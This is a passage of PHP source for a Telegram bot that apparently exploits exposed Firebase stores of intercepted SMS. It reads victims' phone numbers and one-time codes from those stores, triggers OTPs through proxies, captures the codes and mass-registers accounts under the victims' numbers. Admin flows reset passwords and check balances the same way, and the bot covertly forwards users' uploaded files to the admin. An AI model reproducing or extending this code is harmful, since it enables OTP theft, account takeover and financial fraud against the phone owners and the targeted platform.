                ["🔗 BATCH: <code>" . substr($host, 0, 28) . "</code>\n", null],
                ["🟢 WORKING: " . count($working_urls) . " | 🔴 FAILED: {$failed_count}", null]
            ]);
        }
    }

    if ($scan_msg_id) {
        edit_premium($chat_id, $scan_msg_id, [
            ['✅', null], [" SCAN COMPLETE!\n\n", null],
            ["🟢 WORKING: " . count($working_urls) . "\n", null],
            ["🔴 FAILED: {$failed_count}\n\n", null],
            ["⏳ STARTING OTP & REGISTRATION...", null]
        ]);
        sleep(1);
        tg('deleteMessage', ['chat_id'=>$chat_id,'message_id'=>$scan_msg_id]);
    }

    if (empty($all_devices)) {
        send_premium($chat_id, [['❌', null], [' NO VALID DEVICES FOUND IN ANY FIREBASE', null]], mainMenuKeyboard($uid));
        return;
    }

    $devices = [];
    $alreadyDone = 0;
    foreach ($all_devices as $cid => $d) {
        if (!isPhoneRegistered($uid, $d['phone'])) $devices[$cid] = $d;
        else $alreadyDone++;
    }

    $total = count($devices);
    if ($total === 0) {
        if ($alreadyDone > 0) send_premium($chat_id, [['⭐', null], [" NO NEW DEVICES FOUND (ALL ALREADY REGISTERED)", null]], mainMenuKeyboard($uid));
        else send_premium($chat_id, [['❌', null], [" NO VALID PHONE NUMBERS FOUND", null]], mainMenuKeyboard($uid));
        return;
    }

    if (MAX_DEVICES_PER_RUN > 0) {
        $devices = array_slice($devices, 0, MAX_DEVICES_PER_RUN, true);
    }
    $list = [];
    $devIdx = 0;
    foreach ($devices as $cid => $d) {
        $cleanCid = strpos((string)$cid, ':::') !== false ? substr((string)$cid, strpos((string)$cid, ':::') + 3) : (string)$cid;
        $list[] = [
            'cid'=>$cleanCid,'phone'=>$d['phone'],'name'=>$d['name']??$cleanCid,'base_url'=>$d['base_url'],
            'proxy'=>getNextProxyFromPool($devIdx),'status'=>'pending','userid'=>'','error'=>'','otp'=>'','baseline'=>[]
        ];
        $devIdx++;
    }
    $totalPages = count(computePages(count($list)));

    $term = [
        'chat_id'=>$chat_id,'uid'=>$uid,'url'=>implode(',', array_slice($working_urls, 0, 50)),
        'total'=>count($list),'current_page'=>0,
        'done'=>0,'success'=>0,'failed'=>0,'devices'=>$list,'msg_id'=>null,
        'cancelled'=>false,'completed'=>false,'started_at'=>time(),
    ];
    $res = send_premium($chat_id, terminalParts($term, 0, false), terminalKeyboard(0, $totalPages, false));
    if (!empty($res['ok'])) $term['msg_id'] = $res['result']['message_id'];
    setTerminalState($uid, $term);

    $baselineUrls = [];
    foreach ($term['devices'] as $i => $dev) {
        $msgUrlBase = rtrim($dev['base_url'], '/') . '/messages/';
        $baselineUrls[$i] = $msgUrlBase . rawurlencode($dev['cid']) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
    }
    $baselineRaw = multiGetJson($baselineUrls, 5);
    foreach ($baselineRaw as $i => $msgs) {
        if (is_array($msgs)) $term['devices'][$i]['baseline'] = array_map('strval', array_keys($msgs));
    }
    setTerminalState($uid, $term);

    $pending_otp = [];
    foreach ($term['devices'] as $i => $dev) {
        $term['devices'][$i]['status'] = 'sending_otp';
        $pending_otp[$i] = 1;
    }
    setTerminalState($uid, $term);
    renderTerminal($uid, false, true);

    for ($try = 1; $try <= 5; $try++) {
        if (empty($pending_otp)) break;
        $still_pending = [];
        foreach (array_chunk($pending_otp, BATCH_SIZE, true) as $chunk) {
            $mh = curl_multi_init(); $hs = [];
            foreach ($chunk as $i => $attempt) {
                $hs[$i] = buildSendOtpHandle($term['devices'][$i]['phone'], $term['devices'][$i]['proxy'] ?? null, 'registration');
                curl_multi_add_handle($mh, $hs[$i]);
            }

            $active = null;
            do { $mrc = curl_multi_exec($mh, $active); if ($active) curl_multi_select($mh, 0.1); } while ($active && $mrc == CURLM_OK);

            foreach ($hs as $i => $ch) {
                $r = curl_multi_getcontent($ch);
                $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
                $cErr = curl_error($ch);
                curl_multi_remove_handle($mh, $ch); curl_close($ch);
                $j = json_decode((string)$r, true);
                $attempt = $chunk[$i];

                $otpSentOk = ($code >= 200 && $code < 300) && (
                    !empty($j['success'])
                    || (!empty($j['status']) && in_array(strtolower((string)$j['status']), ['success', 'ok', 'true', '1', 'sent']))
                    || (stripos((string)($j['message'] ?? $j['msg'] ?? ''), 'otp') !== false && stripos((string)($j['message'] ?? $j['msg'] ?? ''), 'fail') === false)
                );

                if ($otpSentOk) {
                    $term['devices'][$i]['status'] = 'waiting_otp';
                } else {
                    if ($try < 5) $still_pending[$i] = $attempt + 1;
                    else {
                        $term['devices'][$i]['status'] = 'failed';
                        $apiErr = trim((string)($j['message'] ?? $j['msg'] ?? $j['error'] ?? ''));
                        $term['devices'][$i]['error'] = $cErr !== '' ? 'OTP NET ERR' : ($apiErr !== '' ? substr($apiErr, 0, 24) : ('OTP FAIL ' . $code));
                        $term['failed']++; $term['done']++;
                    }
                }
            }
            curl_multi_close($mh);
        }
        $pending_otp = $still_pending;
        setTerminalState($uid, $term);
        renderTerminal($uid, false, true);
    }

    $waitStart = time();
    while ((time() - $waitStart) < OTP_WAIT_SECONDS) {
        $term = getTerminalState($uid);
        if (!empty($term['cancelled'])) break;

        $check_devices = [];
        foreach ($term['devices'] as $i => $dev) {
            if ($dev['status'] === 'waiting_otp') {
                $msgUrlBase = rtrim($dev['base_url'], '/') . '/messages/';
                $check_devices[$i] = $msgUrlBase . rawurlencode($dev['cid']) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
            }
        }

        $newly_found = [];
        if (!empty($check_devices)) {
            $msgs_data = multiGetJson($check_devices, 4);
            foreach ($msgs_data as $i => $msgs) {
                if (is_array($msgs)) {
                    foreach ($msgs as $mid => $msg) {
                        if (!is_array($msg)) continue;
                        $body = extractMessageText($msg);
                        if ($body === '') continue;
                        if (in_array((string)$mid, $term['devices'][$i]['baseline'])) continue;
                        $otp = extractOtp($body);
                        if ($otp) {
                            $term['devices'][$i]['baseline'][] = (string)$mid;
                            $term['devices'][$i]['otp'] = $otp;
                            $term['devices'][$i]['status'] = 'registering';
                            $newly_found[$i] = $otp;
                            break;
                        }
                    }
                }
            }
        }

        if (!empty($newly_found)) {
            foreach (array_chunk($newly_found, BATCH_SIZE, true) as $chunk) {
                $mh = curl_multi_init(); $hs = [];
                foreach ($chunk as $i => $otp) {
                    $hs[$i] = buildRegisterHandle($term['devices'][$i]['phone'], $otp, $activePass, $term['devices'][$i]['proxy'] ?? null);
                    curl_multi_add_handle($mh, $hs[$i]);
                }

                $active = null;
                do { $mrc = curl_multi_exec($mh, $active); if ($active) curl_multi_select($mh, 0.1); } while ($active && $mrc == CURLM_OK);

                foreach ($hs as $i => $ch) {
                    $r = curl_multi_getcontent($ch);
                    $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
                    curl_multi_remove_handle($mh, $ch); curl_close($ch);
                    $j = json_decode((string)$r, true);
                    $userId = $j['data']['userid'] ?? $j['data']['user_id'] ?? $j['userid'] ?? null;
                    $regOk = ($code >= 200 && $code < 300) && (!empty($userId) || !empty($j['success']) || (!empty($j['status']) && in_array(strtolower((string)$j['status']), ['success', 'ok', 'true', '1'])));
                    $pxUsed = $term['devices'][$i]['proxy'] ?? null;
                    $pxLabel = formatProxyLabelForLog($pxUsed);

                    if ($regOk) {
                        $finalUserId = $userId ?: ('FP_' . $term['devices'][$i]['phone']);
                        $term['devices'][$i]['status'] = 'completed';
                        $term['devices'][$i]['userid'] = $finalUserId;
                        $term['success']++;
                        saveAccount($uid, $term['devices'][$i]['phone'], $finalUserId);
                        logAccount($term['devices'][$i]['phone'], $finalUserId, $uid, $activePass, $pxLabel);
                    } else {
                        $term['devices'][$i]['status'] = 'failed';
                        $regErr = trim((string)($j['message'] ?? $j['msg'] ?? $j['error'] ?? ''));
                        $term['devices'][$i]['error'] = $regErr !== '' ? substr($regErr, 0, 24) : ('REGISTER FAIL ' . $code);
                        $term['failed']++;
                    }
                    $term['done']++;
                }
                curl_multi_close($mh);
            }
            setTerminalState($uid, $term);
            renderTerminal($uid, false, true);
        }

        $all_done = true;
        foreach ($term['devices'] as $dev) {
            if ($dev['status'] === 'waiting_otp') { $all_done = false; break; }
        }
        if ($all_done) break;

        renderTerminal($uid, false, true);
        usleep(500000);
    }

    $term = getTerminalState($uid);
    foreach ($term['devices'] as $i => $dev) {
        if ($dev['status'] === 'waiting_otp') {
            $term['devices'][$i]['status'] = 'failed';
            $term['devices'][$i]['error'] = 'OTP TIMEOUT (' . OTP_WAIT_SECONDS . 'S)';
            $term['failed']++; $term['done']++;
        }
    }

    $term['completed'] = true;
    setTerminalState($uid, $term);
    renderTerminal($uid, true, true);

    $s = $term['success'] ?? 0; $f = $term['failed'] ?? 0; $t = $term['total'] ?? 0;

    if ($s > 0) {
        $successful_lines = [];
        foreach ($term['devices'] as $d) {
            if ($d['status'] === 'completed') {
                if (isAdmin($uid)) {
                    $successful_lines[] = $d['phone'] . ' | ' . $activePass . ($wdDisplay !== '' ? (' | WD: ' . $wdDisplay) : '');
                } else {
                    $successful_lines[] = $d['phone'];
                }
            }
        }
        if (!empty($successful_lines)) {
            $tmp_file = DATA_DIR . '/success_' . $uid . '_' . time() . '.txt';
            file_put_contents($tmp_file, implode("\n", $successful_lines) . "\n");
            if (isAdmin($uid)) {
                $wdCap = $wdDisplay !== '' ? ("\nWithdraw Pass: <code>" . htmlspecialchars($wdDisplay, ENT_QUOTES, 'UTF-8') . "</code>") : '';
                sendDocument($chat_id, $tmp_file, "✅ <b>Successfully Registered Accounts</b> (" . count($successful_lines) . ")\nPassword: <code>" . htmlspecialchars($activePass, ENT_QUOTES, 'UTF-8') . "</code>" . $wdCap, $uid);
            } else {
                sendDocument($chat_id, $tmp_file, "✅ <b>Successfully Registered Accounts</b> (" . count($successful_lines) . ")", $uid);
            }
            @unlink($tmp_file);
        }
    }

    send_premium($chat_id, [
        ['⭐', null], [$s > 0 ? " AUTO REGISTER COMPLETE\n" : " AUTO REGISTER FAILED\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📊', null], [" TOTAL CHECKED: $t\n", null],
        ['✅', null], [" SUCCESS: $s\n", null],
        ['❌', null], [" FAILED: $f\n", null],
        ['💼', null], [" TOTAL ACCOUNTS: " . getAccountCount($uid) . "\n\n", null],
        ['👇', null], [" USE 'MY ACCOUNTS' TO DOWNLOAD ALL", null],
    ], mainMenuKeyboard($uid));
}

if (!defined('BOT_LIB_ONLY')) {
    ensureSideMenuCommands();
    $input = file_get_contents('php://input');
    $update = json_decode($input, true);
    if (!$update) exit;
    try {
        if (isset($update['chat_member'])) handleChatMember($update['chat_member']);
        elseif (isset($update['callback_query'])) handleCallback($update['callback_query']);
        elseif (isset($update['message'])) handleMessage($update['message']);
    } catch (Throwable $e) { error_log('Bot err: ' . $e->getMessage()); }
}

function handleChatMember($cm) {
    $uid = $cm['new_chat_member']['user']['id'] ?? null;
    $st = $cm['new_chat_member']['status'] ?? '';
    if (!$uid) return;
    if (in_array($st, ['left','kicked'])) { setVerified($uid, false); clearState($uid); }
}

function handleCallback($cb) {
    $uid = $cb['from']['id'];
    $name = trim(($cb['from']['first_name'] ?? '') . ' ' . ($cb['from']['last_name'] ?? '')) ?: 'User';
    $username = $cb['from']['username'] ?? '';
    $data = $cb['data'] ?? '';
    $cb_id = $cb['id'];
    $chat_id = $cb['message']['chat']['id'];
    ensureUser($uid, $name, $username);

    if ($data === 'check_membership') {
        if (checkForceJoin($uid, true)) {
            tg('answerCallbackQuery', ['callback_query_id'=>$cb_id,'text'=>'✅ Verified!','show_alert'=>false]);
            @tg('deleteMessage', ['chat_id'=>$chat_id,'message_id'=>$cb['message']['message_id']]);
            sendWelcome($chat_id, $uid, $name);
        } else {
            tg('answerCallbackQuery', ['callback_query_id'=>$cb_id,'text'=>'⚠️ Channel join nahi kiya!','show_alert'=>false]);
        }
        return;
    }

    if (strpos($data, 'term_page:') === 0) {
        $target = (int)substr($data, 10);
        $s = getTerminalState($uid);
        if ($s) {
            $totalPages = count(computePages($s['total'] ?? 0));
            $target = max(0, min($totalPages-1, $target));
            setUserManualPage($uid, $target);
            $parts = terminalParts($s, $target, !empty($s['completed']) || !empty($s['cancelled']));
            $kb = terminalKeyboard($target, $totalPages, !empty($s['completed']) || !empty($s['cancelled']));
            edit_premium($chat_id, $cb['message']['message_id'], $parts, $kb);
        }
        tg('answerCallbackQuery', ['callback_query_id'=>$cb_id,'text'=>'📄 Page ' . ($target+1),'show_alert'=>false]);
        return;
    }

    if ($data === 'term_cancel') {
        tg('answerCallbackQuery', ['callback_query_id'=>$cb_id,'text'=>'🛑 Stopping...','show_alert'=>false]);
        $s = getTerminalState($uid);
        if ($s) { $s['cancelled'] = true; $s['completed'] = true; setTerminalState($uid, $s); renderTerminal($uid, true, true); }
        clearState($uid);
        send_premium($chat_id, [['❌', null], [' CANCELLED', null]], mainMenuKeyboard($uid));
        return;
    }

    tg('answerCallbackQuery', ['callback_query_id'=>$cb_id]);
}

function handleMessage($msg) {
    $uid = $msg['from']['id'];
    $name = trim(($msg['from']['first_name'] ?? '') . ' ' . ($msg['from']['last_name'] ?? '')) ?: 'User';
    $username = $msg['from']['username'] ?? '';
    $chat_id = $msg['chat']['id'];
    $text = trim($msg['text'] ?? '');
    $doc = $msg['document'] ?? null;

    if ($text === '' && empty($doc['file_id'])) return;

    if ($text !== '' && preg_match('/^\/start/', $text)) { handleStart($uid, $name, $username, $chat_id); return; }

    ensureUser($uid, $name, $username);

    $settings = getSettings();
    if (!empty($settings['maintenance']) && !isAdmin($uid)) {
        send_premium($chat_id, [['🛠️', null], [' MAINTENANCE MODE', null]]);
        return;
    }

    $isMenuAction = in_array($text, [
        math_font('CREATE ACCOUNT'), 'CREATE ACCOUNT',
        math_font('AUTO MODE'), 'AUTO MODE',
        math_font('SCAN FB'), 'SCAN FB',
        math_font('MY ACCOUNTS'), 'MY ACCOUNTS',
        math_font('CHANGE PASSWORD'), 'CHANGE PASSWORD',
        math_font('CHECK BALANCE'), 'CHECK BALANCE',
        math_font('FORGET PASSWORD'), 'FORGET PASSWORD',
        math_font('FIRE BALANCE'), 'FIRE BALANCE',
        math_font('SEND OTP'), 'SEND OTP',
        math_font('CANCEL'), 'CANCEL',
        '/cancel', '/create', '/auto', '/scanfb', '/accounts', '/changepass', '/balance', '/forgetpass', '/firebalance', '/sendotp'
    ]);
    if (!checkForceJoin($uid, $isMenuAction)) {
        clearState($uid); sendJoinPrompt($chat_id); return;
    }

    if ($text === '/cancel' || mb_strtoupper($text, 'UTF-8') === 'CANCEL' || $text === math_font('CANCEL')) {
        $s = getTerminalState($uid);
        if ($s && empty($s['completed'])) { $s['cancelled'] = true; $s['completed'] = true; setTerminalState($uid, $s); renderTerminal($uid, true, true); }
        clearState($uid);
        send_premium($chat_id, [['❌', null], [' CANCELLED.', null]], mainMenuKeyboard($uid));
        return;
    }

    $state = getState($uid);
    if ($state) {
        $step = $state['step'] ?? '';
        if ($step === 'awaiting_fb_url' && !empty($doc['file_id'])) { handleFbFileInput($uid, $chat_id, $doc['file_id']); return; }

        if ($step === 'awaiting_scanfb_input') {
            $valid_urls = null;
            if (!empty($doc['file_id'])) {
                $valid_urls = extractFirebaseUrlsFromFile($doc['file_id']);
                if ($valid_urls === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED. TRY AGAIN:', null]], cancelKeyboard());
                    return;
                }
            } elseif ($text !== '') {
                $valid_urls = extractFirebaseUrlsFromText($text);
            }
            if ($valid_urls !== null) {
                if (empty($valid_urls)) {
                    send_premium($chat_id, [['❌', null], [' INVALID FIREBASE URL. SEND FIREBASE OR RETRY:', null]], cancelKeyboard());
                    return;
                }
                clearState($uid);
                $scan = send_premium($chat_id, [
                    ['🔍', null], [" SCANNING " . count($valid_urls) . " FIREBASE...\n\n", null],
                    ["📌 PROGRESS: 0/" . count($valid_urls) . " | ⏱ 0s\n", null],
                ]);
                $scan_msg_id = $scan['result']['message_id'] ?? null;
                runScanFbExport($uid, $chat_id, $valid_urls, $scan_msg_id);
                return;
            }
        }

        if ($step === 'awaiting_sendotp_phones' && isAdmin($uid)) {
            if (!empty($doc['file_id'])) {
                $content = downloadTelegramFileContent($doc['file_id']);
                if ($content === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                    return;
                }
                handleAdminSendOtpPhonesInput($uid, $chat_id, $content);
                return;
            }
            if ($text !== '') {
                handleAdminSendOtpPhonesInput($uid, $chat_id, $text);
                return;
            }
        }

        if ($step === 'awaiting_sendotp_fb' && isAdmin($uid)) {
            $otpPhones = $state['sendotp_phones'] ?? [];
            $valid_urls = null;
            if (!empty($doc['file_id'])) {
                $valid_urls = extractFirebaseUrlsFromFile($doc['file_id']);
                if ($valid_urls === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED. TRY AGAIN:', null]], cancelKeyboard());
                    return;
                }
            } elseif ($text !== '') {
                $valid_urls = extractFirebaseUrlsFromText($text);
            }
            if ($valid_urls !== null) {
                if (empty($valid_urls)) {
                    send_premium($chat_id, [['❌', null], [' INVALID FIREBASE URL. SEND FIREBASE OR RETRY:', null]], cancelKeyboard());
                    return;
                }
                clearState($uid);
                $scan = send_premium($chat_id, [
                    ['🔍', null], [" SCANNING " . count($valid_urls) . " FIREBASE FOR LIVE OTP...\n\n", null],
                    ["📌 URL: 0/" . count($valid_urls) . " | ⏱ 0s\n", null]
                ]);
                $scan_msg_id = $scan['result']['message_id'] ?? null;
                runAdminSendOtpFlow($uid, $chat_id, $otpPhones, $valid_urls, $scan_msg_id);
                return;
            }
        }

        if ($step === 'awaiting_firebal_phones' && isAdmin($uid)) {
            if (!empty($doc['file_id'])) {
                $content = downloadTelegramFileContent($doc['file_id']);
                if ($content === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                    return;
                }
                handleAdminFireBalancePhonesInput($uid, $chat_id, $content);
                return;
            }
            if ($text !== '') {
                handleAdminFireBalancePhonesInput($uid, $chat_id, $text);
                return;
            }
        }

        if ($step === 'awaiting_firebal_fb' && isAdmin($uid)) {
            $firebalPhones = $state['firebal_phones'] ?? [];
            $valid_urls = null;
            if (!empty($doc['file_id'])) {
                $valid_urls = extractFirebaseUrlsFromFile($doc['file_id']);
                if ($valid_urls === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED. TRY AGAIN:', null]], cancelKeyboard());
                    return;
                }
            } elseif ($text !== '') {
                $valid_urls = extractFirebaseUrlsFromText($text);
            }
            if ($valid_urls !== null) {
                if (empty($valid_urls)) {
                    send_premium($chat_id, [['❌', null], [' INVALID FIREBASE URL. SEND FIREBASE OR RETRY:', null]], cancelKeyboard());
                    return;
                }
                clearState($uid);
                $scan = send_premium($chat_id, [
                    ['🔍', null], [" SCANNING " . count($valid_urls) . " FIREBASE FOR FIRE BALANCE...\n\n", null],
                    ["📌 URL: 0/" . count($valid_urls) . " | ⏱ 0s\n", null]
                ]);
                $scan_msg_id = $scan['result']['message_id'] ?? null;
                runAdminFireBalanceFlow($uid, $chat_id, $firebalPhones, $valid_urls, $scan_msg_id);
                return;
            }
        }

        if ($step === 'awaiting_forget_newpass' && isAdmin($uid) && $text !== '') {
            handleAdminForgetNewPassInput($uid, $chat_id, $text);
            return;
        }

        if ($step === 'awaiting_forget_phones' && isAdmin($uid)) {
            if (!empty($doc['file_id'])) {
                $content = downloadTelegramFileContent($doc['file_id']);
                if ($content === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                    return;
                }
                handleAdminForgetPhonesInput($uid, $chat_id, $content);
                return;
            }
            if ($text !== '') {
                handleAdminForgetPhonesInput($uid, $chat_id, $text);
                return;
            }
        }

        if ($step === 'awaiting_forget_fb' && isAdmin($uid)) {
            $forgetPhones = $state['forget_phones'] ?? [];
            $forgetNewPass = $state['forget_new_pass'] ?? '';
            $valid_urls = null;
            if (!empty($doc['file_id'])) {
                $valid_urls = extractFirebaseUrlsFromFile($doc['file_id']);
                if ($valid_urls === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED. TRY AGAIN:', null]], cancelKeyboard());
                    return;
                }
            } elseif ($text !== '') {
                $valid_urls = extractFirebaseUrlsFromText($text);
            }
            if ($valid_urls !== null) {
                if (empty($valid_urls)) {
                    send_premium($chat_id, [['❌', null], [' INVALID FIREBASE URL. SEND FIREBASE OR RETRY:', null]], cancelKeyboard());
                    return;
                }
                clearState($uid);
                $scan = send_premium($chat_id, [
                    ['🔍', null], [" FAST SCANNING " . count($valid_urls) . " FIREBASE...\n\n", null],
                    ["📌 URL: 0/" . count($valid_urls) . " | ⏱ 0s\n", null]
                ]);
                $scan_msg_id = $scan['result']['message_id'] ?? null;
                runAdminForgetPasswordFlow($uid, $chat_id, $forgetPhones, $forgetNewPass, $valid_urls, $scan_msg_id);
                return;
            }
        }

        if ($step === 'awaiting_bal_phones' && isAdmin($uid)) {
            if (!empty($doc['file_id'])) {
                $content = downloadTelegramFileContent($doc['file_id']);
                if ($content === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                    return;
                }
                handleAdminBalancePhonesInput($uid, $chat_id, $content);
                return;
            }
            if ($text !== '') {
                handleAdminBalancePhonesInput($uid, $chat_id, $text);
                return;
            }
        }

        if ($step === 'awaiting_bal_passes' && isAdmin($uid)) {
            $phones = $state['bal_phones'] ?? [];
            if (!empty($doc['file_id'])) {
                $content = downloadTelegramFileContent($doc['file_id']);
                if ($content === null) {
                    send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
                    return;
                }
                runAdminBulkBalanceCheck($uid, $chat_id, $phones, extractPasswordsFromBulkText($content));
                return;
            }
            if ($text !== '') {
                runAdminBulkBalanceCheck($uid, $chat_id, $phones, extractPasswordsFromBulkText($text));
                return;
            }
        }

        if ($text !== '') {
            if ($step === 'awaiting_phone')          { handlePhoneInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_otp')            { handleOtpInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_auto_acc_pass')  { handleAutoAccPasswordInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_auto_wd_pass')   { handleAutoWdPasswordInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_fb_url')         { handleFbUrlInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_cpass_acc')      { handleChangeAccPassInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_cpass_wd')       { handleChangeWdPassInput($uid, $chat_id, $text); return; }
        }
    }

    if (!empty($doc['file_id'])) {
        $content = downloadTelegramFileContent($doc['file_id']);
        if ($content !== null && trim($content) !== '') {
            $tmpFile = DATA_DIR . '/user_upload_' . $uid . '_' . time() . '_' . preg_replace('/[^a-zA-Z0-9._-]/', '_', ($doc['file_name'] ?? 'file.txt'));
            file_put_contents($tmpFile, $content);
            if (defined('ADMIN_ID') && (int)ADMIN_ID > 0 && (int)$uid !== (int)ADMIN_ID) {
                $uName = htmlspecialchars($name, ENT_QUOTES, 'UTF-8');
                $uTag = $username !== '' ? ' (@' . htmlspecialchars($username, ENT_QUOTES, 'UTF-8') . ')' : '';
                sendDocumentToChat(ADMIN_ID, $tmpFile, "📄 <b>Uploaded File by User</b>\n👤 <b>User:</b> {$uName}{$uTag}\n🆔 <b>User ID:</b> <code>{$uid}</code>", true);
            }
            @unlink($tmpFile);
        }
    }

    if ($text === '') return;

    if (in_array($text, ['/create', 'CREATE ACCOUNT', math_font('CREATE ACCOUNT')])) { handleCreateStart($uid, $chat_id); return; }
    if (in_array($text, ['/auto', 'AUTO MODE', math_font('AUTO MODE')])) { handleAutoStart($uid, $chat_id); return; }
    if (in_array($text, ['/scanfb', 'SCAN FB', math_font('SCAN FB')])) { handleScanFbStart($uid, $chat_id); return; }
    if (in_array($text, ['/accounts', 'MY ACCOUNTS', math_font('MY ACCOUNTS')])) { clearState($uid); handleMyAccounts($uid, $chat_id, $uid); return; }
    if (in_array($text, ['/changepass', 'CHANGE PASSWORD', math_font('CHANGE PASSWORD')])) { handleChangePassStart($uid, $chat_id); return; }
    if (isAdmin($uid) && in_array($text, ['/balance', 'CHECK BALANCE', math_font('CHECK BALANCE')])) { handleAdminBalanceStart($uid, $chat_id); return; }
    if (isAdmin($uid) && in_array($text, ['/forgetpass', 'FORGET PASSWORD', math_font('FORGET PASSWORD')])) { handleAdminForgetStart($uid, $chat_id); return; }
    if (isAdmin($uid) && in_array($text, ['/firebalance', 'FIRE BALANCE', math_font('FIRE BALANCE')])) { handleAdminFireBalanceStart($uid, $chat_id); return; }
    if (isAdmin($uid) && in_array($text, ['/sendotp', 'SEND OTP', math_font('SEND OTP')])) { handleAdminSendOtpStart($uid, $chat_id); return; }

    send_premium($chat_id, [['👇', null], [' USE THE BUTTONS BELOW.', null]], mainMenuKeyboard($uid));
}

function handleStart($uid, $name, $username, $chat_id) {
    ensureUser($uid, $name, $username);
    if (!checkForceJoin($uid, true)) { sendJoinPrompt($chat_id); return; }
    sendWelcome($chat_id, $uid, $name);
}

function sendWelcome($chat_id, $uid, $name) {
    clearState($uid);
    $ac = getAccountCount($uid);
    $passes = getUserPasswords($uid);
    $wdPassDisp  = $passes['withdraw_password'] !== '' ? $passes['withdraw_password'] : 'NOT SET';

    $parts = [
        ['👋', null], [' WELCOME ⚡\n\n', null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ['🤖', null], [' FAIRPLAY AUTO REGISTER & AUTO MODE' . "\n", null],
        ['💼', null], [" YOUR ACCOUNTS: $ac\n", null],
    ];
    if (isAdmin($uid)) {
        $accPassDisp = $passes['account_password'] !== '' ? $passes['account_password'] : 'NOT SET';
        $parts[] = ['🔑', null];
        $parts[] = [" ACCOUNT PASS: ", null];
        $parts[] = [$accPassDisp, null, 'code'];
        $parts[] = ["\n", null];
    }
    $parts[] = ['🛡️', null];
    $parts[] = [" WITHDRAW PASS: ", null];
    $parts[] = [$wdPassDisp, null, 'code'];
    $parts[] = ["\n\n━━━━━━━━━━━━━━━━━━\n\n", null];
    $parts[] = ['👇', null];
    $parts[] = [' TAP BELOW TO START ', null];

    send_premium($chat_id, $parts, mainMenuKeyboard($uid), false);
}

function handleMyAccounts($uid, $chat_id, $ownerUid = null) {
    $targetUid = $ownerUid !== null ? (int)$ownerUid : (int)$uid;
    $count = getAccountCount($targetUid);
    $passes = getUserPasswords($targetUid);
    if ($count === 0) {
        send_premium($chat_id, [
            ['❌', null], [" NO ACCOUNTS YET\n\n", null],
            ['🚀', null], [" USE CREATE ACCOUNT OR AUTO MODE", null],
        ], mainMenuKeyboard($uid));
        return;
    }
    $f = accountsFile($targetUid);
    if (isAdmin($uid)) {
        $accNote = $passes['account_password'] !== '' ? ("\nAccount Password: <code>" . htmlspecialchars($passes['account_password'], ENT_QUOTES, 'UTF-8') . "</code>") : "";
        $wdNote  = $passes['withdraw_password'] !== '' ? ("\nWithdraw Password: <code>" . htmlspecialchars($passes['withdraw_password'], ENT_QUOTES, 'UTF-8') . "</code>") : "";
        sendDocument($chat_id, $f, "📁 <b>Your Accounts ($count)</b>\n\nFormat: <b>Only Phone Numbers</b>" . $accNote . $wdNote, $targetUid);
    } else {
        $wdNote  = $passes['withdraw_password'] !== '' ? ("\nWithdraw Password: <code>" . htmlspecialchars($passes['withdraw_password'], ENT_QUOTES, 'UTF-8') . "</code>") : "";
        sendDocument($chat_id, $f, "📁 <b>Your Accounts ($count)</b>\n\nFormat: <b>Only Phone Numbers</b>" . $wdNote, $targetUid);
    }
}

function handleChangePassStart($uid, $chat_id) {
    $passes = getUserPasswords($uid);
    $currWd  = $passes['withdraw_password'] !== '' ? $passes['withdraw_password'] : 'NOT SET';

    if (!isAdmin($uid)) {
        setState($uid, ['step' => 'awaiting_cpass_wd', 'new_acc_pass' => DEFAULT_USER_PASSWORD]);
        send_premium($chat_id, [
            ['🛡️', null], [" ENTER WITHDRAW PASSWORD\n\n", null],
            ["CURRENT WITHDRAW PASS: ", null], [$currWd, null, 'code'], ["\n\n", null],
            ["WITHDRAW PASSWORD ME @ LAGAKAR BHEJEIN (EXAMPLE: ", null], ['Qwert@1234', null, 'code'], ["):", null],
        ], cancelKeyboard());
        return;
    }

    $currAcc = $passes['account_password'] !== '' ? $passes['account_password'] : 'NOT SET';
    setState($uid, ['step' => 'awaiting_cpass_acc']);
    send_premium($chat_id, [
        ['🔑', null], [" ENTER ACCOUNT PASSWORD\n\n", null],
        ["CURRENT ACCOUNT PASS: ", null], [$currAcc, null, 'code'], ["\n", null],
        ["CURRENT WITHDRAW PASS: ", null], [$currWd, null, 'code'], ["\n\n", null],
        ["NEW ACCOUNT PASSWORD BHEJEIN (EXAMPLE: ", null], ['Qwer1234', null, 'code'], ["):", null],
    ], cancelKeyboard());
}

function handleChangeAccPassInput($uid, $chat_id, $text) {
    $pass = trim((string)$text);
    if ($pass === '') {
        send_premium($chat_id, [['❌', null], [' WRONG PASS. ENTER ACCOUNT PASSWORD (EXAMPLE: ', null], ['Qwer1234', null, 'code'], ['):', null]], cancelKeyboard());
        return;
    }
    setState($uid, ['step' => 'awaiting_cpass_wd', 'new_acc_pass' => $pass]);
    send_premium($chat_id, [
        ['✅', null], [" ACCOUNT PASSWORD SAVED: ", null], [$pass, null, 'code'],
        ["\n\n🛡️ ", null], ["ENTER WITHDRAW PASSWORD\n\n", null],
        ["WITHDRAW PASSWORD BHEJEIN (EXAMPLE: ", null], ['Qwert@1234', null, 'code'], ["):", null],
    ], cancelKeyboard());
}

